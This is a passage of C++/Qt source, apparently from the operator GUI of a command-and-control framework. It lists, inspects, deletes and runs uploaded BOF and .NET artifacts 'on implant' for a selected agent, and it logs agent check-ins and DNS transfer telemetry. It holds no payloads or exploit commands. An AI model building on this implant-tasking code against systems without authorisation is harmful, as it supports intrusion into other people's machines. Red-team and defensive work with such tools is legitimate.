    m_uploadHashes.insert(
        name,
        QString::fromLatin1(
            QCryptographicHash::hash(raw, QCryptographicHash::Sha256).toHex()));
    lib.upload(name, raw);
    showStatusMessage(QStringLiteral("uploading %1...").arg(name),
                      kStatusNoticeMs);
}

// Run-on-implant flow: record + agent guards, then the typed-command
// path. The descriptor builds the command (`bof <id>` vs `dotnet <mode>
// <id>`), so echo, dispatch matching and console rendering come free.
void MainWindow::runSelectedArtifact(const ArtifactLibrary &lib)
{
    const QJsonObject record = selectedArtifactRecord(lib.table);
    if (!requireSelection(statusMessageSink(), !record.isEmpty(), lib.selectedWhat)) {
        return;
    }
    if (!requireSelection(statusMessageSink(), !m_selectedAgentId.isEmpty(),
                          QStringLiteral("an agent"))) {
        return;
    }
    runCommandLine(lib.runCommand(record));
}

// Delete flow: record guard → confirmDestructive → API delete. The
// confirmation names the record and what losing it costs; the record
// noun ("object"/"file") is per-resource prose.
void MainWindow::deleteArtifact(const ArtifactLibrary &lib)
{
    const QJsonObject record = selectedArtifactRecord(lib.table);
    if (!requireSelection(statusMessageSink(), !record.isEmpty(), lib.selectedWhat)) {
        return;
    }
    const qint64 id = jsonId(record.value(QStringLiteral("id")));
    if (confirmDestructive(
            this, QStringLiteral("Delete %1").arg(lib.displayName),
            QStringLiteral("Delete %1 %2 (%3)? Tasks referencing "
                           "it will dispatch without the %4 and "
                           "fail on the implant.")
                .arg(lib.displayName, QString::number(id),
                     record.value(QStringLiteral("name")).toString(), lib.recordNoun))) {
        lib.remove(id);
    }
}

// Selection debug line: the record's full identity once per selection
// (the sha256 is elided in the table, and "run this" needs the name for
// the command). The run-with clause is per-resource — BOFs always run
// bare, .NET states its explicit mode; %1 in the hint is the record id.
void MainWindow::onArtifactRowChanged(const ArtifactLibrary &lib, int row)
{
    if (row < 0) {
        return;
    }
    // Column-only moves within the same row are not new selections (the
    // old code repeated the debug line on every cell click — audit §7.4).
    if (m_lastRows.value(lib.table, -1) == row) {
        return;
    }
    m_lastRows.insert(lib.table, row);
    const QJsonObject record = selectedArtifactRecord(lib.table);
    if (record.isEmpty()) {
        return;
    }
    const QString id = QString::number(jsonId(record.value(QStringLiteral("id"))));
    appendConsole(QStringLiteral("%1 %2: %3 (%4 bytes, sha256 %5) — run with %6")
                      .arg(lib.commandWord, id,
                           record.value(QStringLiteral("name")).toString(),
                           QString::number(jsonId(record.value(QStringLiteral("size")))),
                           record.value(QStringLiteral("sha256")).toString(),
                           lib.runHint.arg(id)),
                  kLogDebug);
}

// -------------------------------------------------------------------- bofs
//
// Stored COFF objects (docs/protocol.md "BOFs"). Upload, Info, Delete and
// Run-on-implant all live in the table's right-click menu; the toolbar
// keeps only Refresh / Upload. Run asks for the target agent id, then rides
// the normal typed-command path (`bof <id>`).

void MainWindow::refreshBofs()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listBofs();
}

void MainWindow::onBofsReceived(const QJsonArray &bofs)
{
    m_bofs = bofs; // cached for the `bof <name>` command resolution
    updateStatusCounts();
    populateArtifactTable(m_bofsTable, bofs);
}

void MainWindow::uploadBof()
{
    uploadArtifact(bofLibrary());
}

void MainWindow::showBofsMenu(const QPoint &pos)
{
    QTableWidgetItem *item = m_bofsTable->itemAt(pos);
    if (!item) {
        return;
    }
    // The menu applies to the row under the cursor: select it first so the
    // shared delete/run flows target the right record.
    m_bofsTable->setCurrentCell(item->row(), 0);
    const QJsonObject record = selectedArtifactRecord(m_bofsTable);
    const qint64 id = jsonId(record.value(QStringLiteral("id")));

    QMenu menu(this);
    auto *infoAction = menu.addAction(QStringLiteral("Info"));
    infoAction->setToolTip(QStringLiteral("Parsed COFF info: header, sections, symbols, imports and relocations"));
    connect(infoAction, &QAction::triggered, this, [this, id]() {
        m_api.getBofInfo(id);
    });
    auto *deleteAction = menu.addAction(QStringLiteral("Delete"));
    connect(deleteAction, &QAction::triggered, this, &MainWindow::deleteBof);
    auto *runAction = menu.addAction(QStringLiteral("Run on implant..."));
    runAction->setToolTip(QStringLiteral("Choose the target agent id"));
    connect(runAction, &QAction::triggered, this, &MainWindow::runSelectedBof);
    menu.exec(m_bofsTable->viewport()->mapToGlobal(pos));
}

void MainWindow::onBofInfoReceived(qint64, const QJsonObject &info)
{
    showBofInfo(info);
}

void MainWindow::showBofInfo(const QJsonObject &info)
{
    const QJsonObject bof = info.value(QStringLiteral("bof")).toObject();
    const QJsonObject coff = info.value(QStringLiteral("coff")).toObject();
    const QString name = bof.value(QStringLiteral("name")).toString();

    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("bofInfoDialog"));
    frameDialog(&dialog, QStringLiteral("COFF info — %1").arg(name));

    auto *tabs = new QTabWidget;
    tabs->setMinimumSize(760, 460);

    // Same read-only table-tab treatment as the Dotnet info dialog.
    auto addTableTab = [&](const QString &title, const QStringList &headers,
                           const QList<QStringList> &rows, const QString &emptyText) {
        auto *page = new QWidget;
        auto *layout = new QVBoxLayout(page);
        auto *table = new QTableWidget(static_cast<int>(rows.size()),
                                       static_cast<int>(headers.size()));
        table->setHorizontalHeaderLabels(headers);
        table->setEditTriggers(QAbstractItemView::NoEditTriggers);
        table->setSelectionBehavior(QAbstractItemView::SelectRows);
        table->horizontalHeader()->setStretchLastSection(true);
        table->verticalHeader()->setVisible(false);
        if (rows.isEmpty()) {
            showTableEmptyState(table, emptyText);
        } else {
            for (int row = 0; row < rows.size(); ++row) {
                for (int column = 0; column < static_cast<int>(rows.at(row).size()); ++column) {
                    table->setItem(row, column, new QTableWidgetItem(rows.at(row).at(column)));
                }
            }
            table->resizeColumnsToContents();
        }
        layout->setContentsMargins(0, 0, 0, 0);
        layout->addWidget(table);
        tabs->addTab(page, title);
    };

    const auto hex = [](const QJsonValue &value) {
        return QStringLiteral("0x%1")
            .arg(QString::number(value.toVariant().toLongLong(), 16).toUpper());
    };
    const auto number = [](const QJsonValue &value) {
        return QString::number(value.toVariant().toLongLong(), 'f', 0);
    };

    QList<QStringList> summary;
    summary << QStringList{QStringLiteral("ID"), number(bof.value(QStringLiteral("id")))}
            << QStringList{QStringLiteral("Name"), name}
            << QStringList{QStringLiteral("Size"),
                           QStringLiteral("%1 (%2)")
                               .arg(humanSize(jsonId(bof.value(QStringLiteral("size")))),
                                    exactBytesText(jsonId(bof.value(QStringLiteral("size")))))}
            << QStringList{QStringLiteral("Created"), bof.value(QStringLiteral("created_at")).toString()}
            << QStringList{QStringLiteral("SHA256"), bof.value(QStringLiteral("sha256")).toString()};
    if (coff.value(QStringLiteral("valid")).toBool()) {
        summary << QStringList{QStringLiteral("Machine"), coff.value(QStringLiteral("machine")).toString()}
                << QStringList{QStringLiteral("Loader supported"),
                               coff.value(QStringLiteral("loader_supported")).toBool() ? QStringLiteral("yes — x64 COFF") : QStringLiteral("no — implant loader accepts x64 only")}
                << QStringList{QStringLiteral("Timestamp"), coff.value(QStringLiteral("timestamp_utc")).toString()}
                << QStringList{QStringLiteral("Characteristics"), hex(coff.value(QStringLiteral("characteristics")))}
                << QStringList{QStringLiteral("Optional header size"), number(coff.value(QStringLiteral("size_of_optional_header")))}
                << QStringList{QStringLiteral("Sections"), number(coff.value(QStringLiteral("number_of_sections")))}
                << QStringList{QStringLiteral("Symbols"), number(coff.value(QStringLiteral("number_of_symbols")))}
                << QStringList{QStringLiteral("Imports"), number(coff.value(QStringLiteral("number_of_imports")))}
                << QStringList{QStringLiteral("Relocations"), number(coff.value(QStringLiteral("number_of_relocations")))}
                << QStringList{QStringLiteral("Image size"), number(coff.value(QStringLiteral("image_size")))}
                << QStringList{QStringLiteral("go entry point"),
                               coff.value(QStringLiteral("has_go_entry")).toBool() ? QStringLiteral("yes") : QStringLiteral("no")};
        const QJsonObject entry = coff.value(QStringLiteral("entry_point")).toObject();
        if (!entry.isEmpty()) {
            summary << QStringList{QStringLiteral("Entry section"), number(entry.value(QStringLiteral("section")))}
                    << QStringList{QStringLiteral("Entry value"), number(entry.value(QStringLiteral("value")))};
        }
    } else {
        summary << QStringList{QStringLiteral("COFF parse"), QStringLiteral("failed or not a COFF object")};
    }
    addTableTab(QStringLiteral("Summary"), {QStringLiteral("Field"), QStringLiteral("Value")},
                summary, QStringLiteral("No summary"));

    QList<QStringList> symbolRows;
    const QJsonArray symbols = coff.value(QStringLiteral("symbols")).toArray();
    for (const QJsonValue &value : symbols) {
        const QJsonObject symbol = value.toObject();
        symbolRows << QStringList{
            number(symbol.value(QStringLiteral("index"))),
            symbol.value(QStringLiteral("name")).toString(),
            number(symbol.value(QStringLiteral("section"))),
            symbol.value(QStringLiteral("section_name")).toString(),
            number(symbol.value(QStringLiteral("value"))),
            number(symbol.value(QStringLiteral("type"))),
            symbol.value(QStringLiteral("storage_name")).toString()};
    }
    addTableTab(QStringLiteral("Symbols"),
                {QStringLiteral("Index"), QStringLiteral("Name"), QStringLiteral("Section"),
                 QStringLiteral("Section name"), QStringLiteral("Value"),
                 QStringLiteral("Type"), QStringLiteral("Storage")},
                symbolRows, QStringLiteral("No symbols"));

    QList<QStringList> importRows;
    const QJsonArray imports = coff.value(QStringLiteral("imports")).toArray();
    for (const QJsonValue &value : imports) {
        const QJsonObject import = value.toObject();
        importRows << QStringList{
            import.value(QStringLiteral("name")).toString(),
            number(import.value(QStringLiteral("value"))),
            number(import.value(QStringLiteral("type")))};
    }
    addTableTab(QStringLiteral("Imports"),
                {QStringLiteral("Name"), QStringLiteral("Value"), QStringLiteral("Type")},
                importRows, QStringLiteral("No undefined imports"));

    QList<QStringList> sectionRows;
    const QJsonArray sections = coff.value(QStringLiteral("sections")).toArray();
    for (const QJsonValue &value : sections) {
        const QJsonObject section = value.toObject();
        sectionRows << QStringList{
            section.value(QStringLiteral("name")).toString(),
            number(section.value(QStringLiteral("virtual_size"))),
            number(section.value(QStringLiteral("virtual_address"))),
            number(section.value(QStringLiteral("size_of_raw_data"))),
            hex(section.value(QStringLiteral("pointer_to_raw_data"))),
            hex(section.value(QStringLiteral("pointer_to_relocations"))),
            number(section.value(QStringLiteral("number_of_relocations"))),
            number(section.value(QStringLiteral("number_of_line_numbers"))),
            hex(section.value(QStringLiteral("characteristics"))),
            number(section.value(QStringLiteral("layout_offset")))};
    }
    addTableTab(QStringLiteral("Sections"),
                {QStringLiteral("Name"), QStringLiteral("VSize"), QStringLiteral("VAddr"),
                 QStringLiteral("Raw size"), QStringLiteral("Raw pointer"),
                 QStringLiteral("Reloc pointer"), QStringLiteral("Relocs"),
                 QStringLiteral("Lines"), QStringLiteral("Characteristics"),
                 QStringLiteral("Layout offset")},
                sectionRows, QStringLiteral("No sections"));

    QList<QStringList> relocationRows;
    const QJsonArray relocations = coff.value(QStringLiteral("relocations")).toArray();
    for (const QJsonValue &value : relocations) {
        const QJsonObject relocation = value.toObject();
        relocationRows << QStringList{
            relocation.value(QStringLiteral("section")).toString(),
            number(relocation.value(QStringLiteral("offset"))),
            number(relocation.value(QStringLiteral("type"))),
            relocation.value(QStringLiteral("type_name")).toString(),
            number(relocation.value(QStringLiteral("symbol_index"))),
            relocation.value(QStringLiteral("symbol")).toString()};
    }
    addTableTab(QStringLiteral("Relocations"),
                {QStringLiteral("Section"), QStringLiteral("Offset"),
                 QStringLiteral("Type"), QStringLiteral("Type name"),
                 QStringLiteral("Symbol index"), QStringLiteral("Symbol")},
                relocationRows, QStringLiteral("No relocations"));

    auto *buttons = new QDialogButtonBox(QDialogButtonBox::Close);
    buttons->button(QDialogButtonBox::Close)->setDefault(true);
    connect(buttons, &QDialogButtonBox::rejected, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addWidget(tabs);
    root->addWidget(buttons);
    dialog.resize(840, 560);
    dialog.exec();
}

void MainWindow::runSelectedBof()
{
    const QJsonObject record = selectedArtifactRecord(m_bofsTable);
    if (!requireSelection(statusMessageSink(), !record.isEmpty(),
                          QStringLiteral("a BOF"))) {
        return;
    }

    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("bofRunDialog"));
    frameDialog(&dialog, QStringLiteral("Run BOF"));

    auto *form = new QFormLayout;
    auto *fileLabel = new QLabel(QStringLiteral("%1  (#%2)")
                                     .arg(record.value(QStringLiteral("name")).toString(),
                                          QString::number(jsonId(record.value(QStringLiteral("id"))))));
    fileLabel->setTextFormat(Qt::PlainText); // stored names are not HTML-safe (§6.10)
    fileLabel->setTextInteractionFlags(Qt::TextSelectableByMouse);
    fileLabel->setWordWrap(true);
    form->addRow(QStringLiteral("Object"), fileLabel);

    auto *agentEdit = new QLineEdit;
    agentEdit->setObjectName(QStringLiteral("bofRunAgentEdit"));
    agentEdit->setText(m_selectedAgentId);
    agentEdit->setPlaceholderText(QStringLiteral("agent id"));
    agentEdit->setToolTip(QStringLiteral("The implant that receives the bof task"));
    form->addRow(QStringLiteral("Agent id"), agentEdit);

    auto *hint = new QLabel(QStringLiteral(
        "The stored object's raw bytes ride to the implant when the task "
        "dispatches. Command-bar arguments can add a bof_pack schema and "
        "typed argv."));
    hint->setWordWrap(true);

    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(QStringLiteral("bofRunOkButton"));
    buttons->button(QDialogButtonBox::Cancel)->setObjectName(QStringLiteral("bofRunCancelButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(hint);
    root->addWidget(buttons);

    if (dialog.exec() != QDialog::Accepted) {
        return;
    }

    const QString agentId = agentEdit->text().trimmed();
    if (agentId.isEmpty()) {
        showStatusMessage(QStringLiteral("enter an agent id"), kStatusGuardMs);
        return;
    }
    if (agentId != m_selectedAgentId) {
        selectAgentRow(agentId);
        if (selectedAgentId() != agentId) {
            // Not in the cached table: ask for a refresh and say so —
            // the id may be valid but not cached yet (audit §6.4).
            scheduleAgentRefresh();
            showStatusMessage(QStringLiteral("agent '%1' not in the table — "
                                             "list refreshed, try again")
                                  .arg(agentId),
                              kStatusGuardMs);
            return;
        }
    }
    // Back through the typed-command path so the dispatch is echoed and
    // registered exactly like `bof <id>`.
    runCommandLine(bofLibrary().runCommand(record));
}

void MainWindow::deleteBof()
{
    deleteArtifact(bofLibrary());
}

void MainWindow::onBofRowChanged(int row, int)
{
    onArtifactRowChanged(bofLibrary(), row);
}

// ------------------------------------------------------------------ dotnets
//
// Stored .NET executables (docs/protocol.md "Dotnet"). Upload, Info,
// Delete and Run-on-implant all live in the table's right-click menu; the
// toolbar keeps only Refresh / Upload. Run asks for the explicit execution
// mode and target agent id, then rides the normal typed-command path.

void MainWindow::refreshDotnets()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listDotnets();
}

void MainWindow::onDotnetsReceived(const QJsonArray &dotnets)
{
    m_dotnets = dotnets; // cached for the `dotnet <mode> <name>` resolution
    updateStatusCounts();
    populateArtifactTable(m_dotnetsTable, dotnets, true);
}

void MainWindow::uploadDotnet()
{
    uploadArtifact(dotnetLibrary());
}

void MainWindow::showDotnetsMenu(const QPoint &pos)
{
    QTableWidgetItem *item = m_dotnetsTable->itemAt(pos);
    if (!item) {
        return;
    }
    // The menu applies to the row under the cursor: select it first so the
    // shared delete/run flows target the right record.
    m_dotnetsTable->setCurrentCell(item->row(), 0);
    const QJsonObject record = selectedArtifactRecord(m_dotnetsTable);
    const qint64 id = jsonId(record.value(QStringLiteral("id")));

    QMenu menu(this);
    auto *infoAction = menu.addAction(QStringLiteral("Info"));
    infoAction->setToolTip(QStringLiteral("Parsed PE info: headers, sections, imports, exports and .NET metadata"));
    connect(infoAction, &QAction::triggered, this, [this, id]() {
        m_api.getDotnetInfo(id);
    });
    auto *deleteAction = menu.addAction(QStringLiteral("Delete"));
    connect(deleteAction, &QAction::triggered, this, &MainWindow::deleteDotnet);
    auto *runAction = menu.addAction(QStringLiteral("Run on implant..."));
    runAction->setToolTip(QStringLiteral("Choose the execution mode and target agent id"));
    connect(runAction, &QAction::triggered, this, &MainWindow::runSelectedDotnet);
    menu.exec(m_dotnetsTable->viewport()->mapToGlobal(pos));
}

void MainWindow::onDotnetInfoReceived(qint64, const QJsonObject &info)
{
    showDotnetInfo(info);
}

void MainWindow::showDotnetInfo(const QJsonObject &info)
{
    const QJsonObject dotnet = info.value(QStringLiteral("dotnet")).toObject();
    const QJsonObject pe = info.value(QStringLiteral("pe")).toObject();
    const QString name = dotnet.value(QStringLiteral("name")).toString();
    const qint64 id = jsonId(dotnet.value(QStringLiteral("id")));

    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("dotnetInfoDialog"));
    frameDialog(&dialog, QStringLiteral("PE info — %1").arg(name));

    auto *tabs = new QTabWidget;
    tabs->setMinimumSize(760, 460);

    // One table-tab builder keeps the six pages visually identical. Empty
    // pages use the shared centered empty state rather than a blank grid.
    auto addTableTab = [&](const QString &title, const QStringList &headers,
                           const QList<QStringList> &rows, const QString &emptyText) {
        auto *page = new QWidget;
        auto *layout = new QVBoxLayout(page);
        auto *table = new QTableWidget(static_cast<int>(rows.size()),
                                       static_cast<int>(headers.size()));
        table->setHorizontalHeaderLabels(headers);
        table->setEditTriggers(QAbstractItemView::NoEditTriggers);
        table->setSelectionBehavior(QAbstractItemView::SelectRows);
        table->horizontalHeader()->setStretchLastSection(true);
        table->verticalHeader()->setVisible(false);
        if (rows.isEmpty()) {
            showTableEmptyState(table, emptyText);
        } else {
            for (int row = 0; row < rows.size(); ++row) {
                for (int column = 0; column < static_cast<int>(rows.at(row).size()); ++column) {
                    table->setItem(row, column, new QTableWidgetItem(rows.at(row).at(column)));
                }
            }
            table->resizeColumnsToContents();
        }
        layout->setContentsMargins(0, 0, 0, 0);
        layout->addWidget(table);
        tabs->addTab(page, title);
    };

    const auto hex = [](const QJsonValue &value) {
        return QStringLiteral("0x%1")
            .arg(QString::number(value.toVariant().toLongLong(), 16).toUpper());
    };
    const auto number = [](const QJsonValue &value) {
        return QString::number(value.toVariant().toLongLong(), 'f', 0);
    };

    QList<QStringList> summary;
    summary << QStringList{QStringLiteral("ID"), number(dotnet.value(QStringLiteral("id")))}
            << QStringList{QStringLiteral("Name"), name}
            << QStringList{QStringLiteral(".NET version"),
                           dotnet.value(QStringLiteral("dotnet_version")).toString().isEmpty()
                               ? QStringLiteral("N/A")
                               : dotnet.value(QStringLiteral("dotnet_version")).toString()}
            << QStringList{QStringLiteral("Size"),
                           QStringLiteral("%1 (%2)")
                               .arg(humanSize(jsonId(dotnet.value(QStringLiteral("size")))),
                                    exactBytesText(jsonId(dotnet.value(QStringLiteral("size")))))}
            << QStringList{QStringLiteral("Created"), dotnet.value(QStringLiteral("created_at")).toString()}
            << QStringList{QStringLiteral("SHA256"), dotnet.value(QStringLiteral("sha256")).toString()};
    if (pe.value(QStringLiteral("valid")).toBool()) {
        summary << QStringList{QStringLiteral("PE format"), pe.value(QStringLiteral("optional_format")).toString()}
                << QStringList{QStringLiteral("Machine"), pe.value(QStringLiteral("machine")).toString()}
                << QStringList{QStringLiteral("Managed"), pe.value(QStringLiteral("managed")).toBool() ? QStringLiteral("yes") : QStringLiteral("no")}
                << QStringList{QStringLiteral("Subsystem"), pe.value(QStringLiteral("subsystem_name")).toString()}
                << QStringList{QStringLiteral("Timestamp"), pe.value(QStringLiteral("timestamp_utc")).toString()}
                << QStringList{QStringLiteral("Entry point"), hex(pe.value(QStringLiteral("entry_point_rva")))}
                << QStringList{QStringLiteral("Image base"), hex(pe.value(QStringLiteral("image_base")))}
                << QStringList{QStringLiteral("Size of image"), number(pe.value(QStringLiteral("size_of_image")))}
                << QStringList{QStringLiteral("Sections"), number(pe.value(QStringLiteral("number_of_sections")))};
    } else {
        summary << QStringList{QStringLiteral("PE parse"), QStringLiteral("failed or not a PE image")};
    }
    addTableTab(QStringLiteral("Summary"), {QStringLiteral("Field"), QStringLiteral("Value")},
                summary, QStringLiteral("No summary"));

    QList<QStringList> dotnetRows;
    const QJsonObject cli = pe.value(QStringLiteral("dotnet")).toObject();
    if (cli.isEmpty()) {
        dotnetRows << QStringList{QStringLiteral(".NET metadata"),
                                  QStringLiteral("native image or metadata not parsed")};
    } else {
        dotnetRows << QStringList{QStringLiteral("CLR version"), cli.value(QStringLiteral("clr_version")).toString()}
                   << QStringList{QStringLiteral("Metadata version"), cli.value(QStringLiteral("metadata_version")).toString()}
                   << QStringList{QStringLiteral("Metadata RVA"), hex(cli.value(QStringLiteral("metadata_rva")))}
                   << QStringList{QStringLiteral("Metadata size"), number(cli.value(QStringLiteral("metadata_size")))}
                   << QStringList{QStringLiteral("Metadata header"),
                                  QStringLiteral("%1.%2")
                                      .arg(number(cli.value(QStringLiteral("metadata_major"))),
                                           number(cli.value(QStringLiteral("metadata_minor"))))}
                   << QStringList{QStringLiteral("Flags"), hex(cli.value(QStringLiteral("flags")))}
                   << QStringList{QStringLiteral("Entry-point token"), hex(cli.value(QStringLiteral("entry_point_token")))}
                   << QStringList{QStringLiteral("Streams"), [&cli]() {
                          QStringList values;
                          for (const QJsonValue &value :
                               cli.value(QStringLiteral("streams")).toArray()) {
                              values << value.toString();
                          }
                          return values.join(QStringLiteral(", "));
                      }()};
    }
    addTableTab(QStringLiteral(".NET info"), {QStringLiteral("Field"), QStringLiteral("Value")},
                dotnetRows, QStringLiteral("No .NET metadata"));

    QList<QStringList> importRows;
    const QJsonArray imports = pe.value(QStringLiteral("imports")).toArray();
    for (const QJsonValue &value : imports) {
        const QJsonObject import = value.toObject();
        const QString dll = import.value(QStringLiteral("dll")).toString();
        const QJsonArray functions = import.value(QStringLiteral("functions")).toArray();
        if (functions.isEmpty()) {
            importRows << QStringList{dll, QStringLiteral("(none)")};
        } else {
            for (const QJsonValue &function : functions) {
                importRows << QStringList{dll, function.toString()};
            }
        }
    }
    addTableTab(QStringLiteral("Imports"), {QStringLiteral("DLL"), QStringLiteral("Function")},
                importRows, QStringLiteral("No imports"));

    QList<QStringList> exportRows;
    const QJsonArray exportFunctions =
        pe.value(QStringLiteral("exports")).toObject().value(QStringLiteral("functions")).toArray();
    for (const QJsonValue &value : exportFunctions) {
        const QJsonObject exportFunction = value.toObject();
        exportRows << QStringList{
            exportFunction.value(QStringLiteral("name")).toString(),
            number(exportFunction.value(QStringLiteral("ordinal"))),
            hex(exportFunction.value(QStringLiteral("function_rva")))};
    }
    addTableTab(QStringLiteral("Exports"),
                {QStringLiteral("Name"), QStringLiteral("Ordinal"), QStringLiteral("Function RVA")},
                exportRows, QStringLiteral("No exports"));

    QList<QStringList> sectionRows;
    const QJsonArray sections = pe.value(QStringLiteral("sections")).toArray();
    for (const QJsonValue &value : sections) {
        const QJsonObject section = value.toObject();
        sectionRows << QStringList{
            section.value(QStringLiteral("name")).toString(),
            hex(section.value(QStringLiteral("virtual_address"))),
            number(section.value(QStringLiteral("virtual_size"))),
            number(section.value(QStringLiteral("size_of_raw_data"))),
            hex(section.value(QStringLiteral("pointer_to_raw_data"))),
            hex(section.value(QStringLiteral("characteristics")))};
    }
    addTableTab(QStringLiteral("Sections"),
                {QStringLiteral("Name"), QStringLiteral("VA"), QStringLiteral("VSize"),
                 QStringLiteral("Raw size"), QStringLiteral("Raw pointer"),
                 QStringLiteral("Characteristics")},
                sectionRows, QStringLiteral("No sections"));

    QList<QStringList> directoryRows;
    const QJsonArray directories = pe.value(QStringLiteral("directories")).toArray();
    for (const QJsonValue &value : directories) {
        const QJsonObject directory = value.toObject();
        directoryRows << QStringList{
            directory.value(QStringLiteral("name")).toString(),
            hex(directory.value(QStringLiteral("virtual_address"))),
            number(directory.value(QStringLiteral("size")))};
    }
    addTableTab(QStringLiteral("Directories"),
                {QStringLiteral("Name"), QStringLiteral("RVA"), QStringLiteral("Size")},
                directoryRows, QStringLiteral("No directories"));

    auto *buttons = new QDialogButtonBox(QDialogButtonBox::Close);
    buttons->button(QDialogButtonBox::Close)->setDefault(true);
    connect(buttons, &QDialogButtonBox::rejected, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addWidget(tabs);
    root->addWidget(buttons);
    dialog.resize(840, 560);
    dialog.exec();
}

void MainWindow::runSelectedDotnet()
{
    const QJsonObject record = selectedArtifactRecord(m_dotnetsTable);
    if (!requireSelection(statusMessageSink(), !record.isEmpty(),
                          QStringLiteral("a .NET file"))) {
        return;
    }

    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("dotnetRunDialog"));
    frameDialog(&dialog, QStringLiteral("Run .NET file"));

    auto *form = new QFormLayout;
    const QString version = record.value(QStringLiteral("dotnet_version")).toString();
    auto *fileLabel = new QLabel(QStringLiteral("%1  (%2, .NET %3)")
                                     .arg(record.value(QStringLiteral("name")).toString(),
                                          QString::number(jsonId(record.value(QStringLiteral("id")))),
                                          version.isEmpty() ? QStringLiteral("version unknown") : version));
    fileLabel->setTextFormat(Qt::PlainText); // stored names are not HTML-safe (§6.10)
    fileLabel->setTextInteractionFlags(Qt::TextSelectableByMouse);
    fileLabel->setWordWrap(true);
    form->addRow(QStringLiteral("File"), fileLabel);

    auto *modeCombo = new QComboBox;
    modeCombo->setObjectName(QStringLiteral("dotnetRunModeCombo"));
    modeCombo->addItem(QStringLiteral("inline — host .NET Framework 4.x in the implant"),
                       QStringLiteral("inline"));
    modeCombo->addItem(QStringLiteral("subproc — spawn as a normal process"),
                       QStringLiteral("subproc"));
    modeCombo->setToolTip(QStringLiteral(
        "inline hosts .NET Framework 4.x assemblies in the implant process;\n"
        "subproc spawns the executable as a normal process (Framework, modern\n"
        "single-file .NET, or native)."));
    form->addRow(QStringLiteral("Mode"), modeCombo);

    auto *agentEdit = new QLineEdit;
    agentEdit->setObjectName(QStringLiteral("dotnetRunAgentEdit"));
    agentEdit->setText(m_selectedAgentId);
    agentEdit->setPlaceholderText(QStringLiteral("agent id"));
    agentEdit->setToolTip(QStringLiteral("The implant that receives the dotnet task"));
    form->addRow(QStringLiteral("Agent id"), agentEdit);

    auto *hint = new QLabel(QStringLiteral(
        "The selected file's stored bytes ride to the implant when the task "
        "dispatches. The mode is always explicit."));
    hint->setWordWrap(true);

    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(QStringLiteral("dotnetRunOkButton"));
    buttons->button(QDialogButtonBox::Cancel)->setObjectName(QStringLiteral("dotnetRunCancelButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(hint);
    root->addWidget(buttons);

    if (dialog.exec() != QDialog::Accepted) {
        return;
    }

    const QString agentId = agentEdit->text().trimmed();
    if (agentId.isEmpty()) {
        showStatusMessage(QStringLiteral("enter an agent id"), kStatusGuardMs);
        return;
    }
    if (agentId != m_selectedAgentId) {
        selectAgentRow(agentId);
        if (selectedAgentId() != agentId) {
            // Not in the cached table: ask for a refresh and say so —
            // the id may be valid but not cached yet (audit §6.4).
            scheduleAgentRefresh();
            showStatusMessage(QStringLiteral("agent '%1' not in the table — "
                                             "list refreshed, try again")
                                  .arg(agentId),
                              kStatusGuardMs);
            return;
        }
    }
    const QString mode = modeCombo->currentData().toString();
    // Back through the typed-command path so the dispatch is echoed and
    // registered exactly like `dotnet inline|subproc <id>`.
    runCommandLine(dotnetLibrary(mode).runCommand(record));
}

void MainWindow::deleteDotnet()
{
    deleteArtifact(dotnetLibrary());
}

void MainWindow::onDotnetRowChanged(int row, int)
{
    onArtifactRowChanged(dotnetLibrary(), row);
}

// ---------------------------------------------------------------- websocket

void MainWindow::onWsEvent(const QJsonObject &event)
{
    // Everything the hub broadcasts is a server-side event: it lands in
    // the Event log tab first, then the per-view handling below routes
    // it to the console / tables it belongs to.
    recordServerEvent(event);
    // The graph follows the same hub stream (agent_*/listener_* structure
    // changes, check-in attribution); it ignores every other event kind.
    m_graphView->applyEvent(event);

    const QString type = event.value(QStringLiteral("type")).toString();
    const QString agentId = event.value(QStringLiteral("agent_id")).toString();

    if (type == QLatin1String("agent_checkin")) {
        const QJsonValue via = event.value(QStringLiteral("listener_id"));
        // Pure telemetry — hidden at the default Info level.
        appendAgentLog(agentId, via.isString()
                                    ? QStringLiteral("checked in via listener %1")
                                          .arg(via.toString())
                                    : QStringLiteral("checked in (main port)"),
                       kLogDebug);
        scheduleAgentRefresh();
        if (agentId == m_selectedAgentId) {
            scheduleTaskRefresh();
        }
    } else if (type == QLatin1String("dns_progress")) {
        // Live transfer telemetry for one implant's DNS exchange: the
        // server mirrors the implant's own "k/N packets" progress for both
        // directions (upload slices and response fetches). Telemetry —
        // Debug level; release implants report it too.
        const QString direction =
            event.value(QStringLiteral("direction")).toString();
        const qint64 done =
            static_cast<qint64>(event.value(QStringLiteral("done")).toDouble());
        const qint64 total =
            static_cast<qint64>(event.value(QStringLiteral("total")).toDouble());
        if (!direction.isEmpty() && total > 0) {
            appendAgentLog(agentId,
                           QStringLiteral("%1 progress %2/%3 packets (%4%)")
                               .arg(direction, QString::number(done),
                                    QString::number(total),
                                    QString::number(done * 100 / total)),
                           kLogDebug);
        }
    } else if (type == QLatin1String("agent_created") ||
               type == QLatin1String("agent_updated")) {
        const QJsonObject agent = event.value(QStringLiteral("agent")).toObject();
        appendAgentLog(agent.value(QStringLiteral("id")).toString(),
                       QStringLiteral("event: %1").arg(type), kLogDebug);
        scheduleAgentRefresh();
    } else if (type == QLatin1String("agent_deleted")) {
        // Redundant-telemetry echo of the REST confirmation (which the
        // originating client already saw at Info); Debug hides it at the
        // default level. The cleanup is the shared one — the originating
        // client runs it from both paths, idempotently.
        appendConsole(QStringLiteral("event: agent deleted — %1").arg(agentId), kLogDebug);
        cleanupAgentDeletion(agentId);
    } else if (type == QLatin1String("listener_created") ||
               type == QLatin1String("listener_updated")) {
